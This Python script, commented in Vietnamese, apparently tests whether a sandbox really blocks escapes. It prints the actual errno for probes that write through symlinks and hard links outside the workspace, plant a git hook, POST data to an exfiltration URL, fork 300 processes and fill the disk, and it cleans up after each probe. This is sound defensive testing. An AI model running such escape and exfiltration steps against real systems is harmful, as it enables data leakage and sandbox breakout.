"""Kiểm định "blocked": in errno/thông điệp THẬT của từng probe, không chỉ chữ blocked.
Chạy trong srt (hoặc container) rồi chạy lại ở cấu hình đã nới đúng một lớp (đối chứng dương).
Mọi thao tác có giới hạn và tự dọn."""
import os, sys, urllib.request, urllib.error, errno
from probes import OUTSIDE, WORKSPACE, GIT_HOOKS, EXFIL_URL

def attempt(name, fn):
    try:
        fn(); print(f"{name}: OK (thành công, không bị chặn)")
    except urllib.error.HTTPError as e:
        print(f"{name}: HTTPError {e.code} {e.reason}")
    except urllib.error.URLError as e:
        print(f"{name}: URLError reason={e.reason!r}")
    except OSError as e:
        print(f"{name}: errno={e.errno} ({errno.errorcode.get(e.errno, '?')}) {e.strerror}")

def cleanup(p):
    if os.path.lexists(p): os.remove(p)

def sym():
    l = os.path.join(WORKSPACE, "v_sym")
    try:
        try: os.symlink(OUTSIDE, l)
        except OSError as e: raise OSError(e.errno, "[bước TẠO symlink] " + e.strerror)
        try: open(l, "a").write("x")
        except OSError as e: raise OSError(e.errno, "[bước GHI xuyên symlink] " + e.strerror)
    finally: cleanup(l)
def hard():
    l = os.path.join(WORKSPACE, "v_hard")
    try:
        try: os.link(OUTSIDE, l)
        except OSError as e: raise OSError(e.errno, "[bước TẠO hard link] " + e.strerror)
        open(l, "a").write("x")
    finally: cleanup(l)
def prelinked():           # hard link có sẵn từ trước (tạo ngoài sandbox bởi người vận hành)
    l = os.path.join(WORKSPACE, "pre_hardlink")
    if not os.path.exists(l): raise OSError(errno.ENOENT, "thiếu pre_hardlink: tạo bằng ln ngoài sandbox")
    open(l, "a").write("x")
def hook():
    p = os.path.join(GIT_HOOKS, "d24_probe_hook")
    try: open(p, "w").write("#!/bin/sh\nexit 0\n")
    finally: cleanup(p)
def plain_outside():       # kiểm tra ghi thường ra ngoài workspace (nền để phân loại)
    p = os.path.expanduser("~/d24_verify_plain")
    try: open(p, "w").write("x")
    finally: cleanup(p)
def exfil():
    urllib.request.urlopen(EXFIL_URL, data=(sys.argv[1] if len(sys.argv) > 1 else "ping").encode(), timeout=3)
def fork():
    import subprocess
    ps = []
    try:
        for _ in range(300): ps.append(subprocess.Popen(["sleep", "3"]))
        print(f"fork: tạo đủ {len(ps)} process")
    except OSError as e: print(f"fork: errno={e.errno} ({errno.errorcode.get(e.errno,'?')}) {e.strerror} sau {len(ps)} process")
    finally:
        for p in ps: p.kill(); p.wait()
def disk():
    p = "/tmp/d24_verify_fill"; n = 0
    try:
        with open(p, "wb") as f:
            for _ in range(256): f.write(os.urandom(1 << 20)); f.flush(); n += 1
        print(f"disk: ghi đủ {n} MB")
    except OSError as e: print(f"disk: errno={e.errno} ({errno.errorcode.get(e.errno,'?')}) {e.strerror} sau {n} MB")
    finally: cleanup(p)

fork(); disk()
for n, f in [("symlink", sym), ("hardlink", hard), ("hardlink_co_san", prelinked), ("git_hook", hook), ("ghi_thuong_ngoai_ws", plain_outside), ("exfil", exfil)]:
    attempt(n, f)
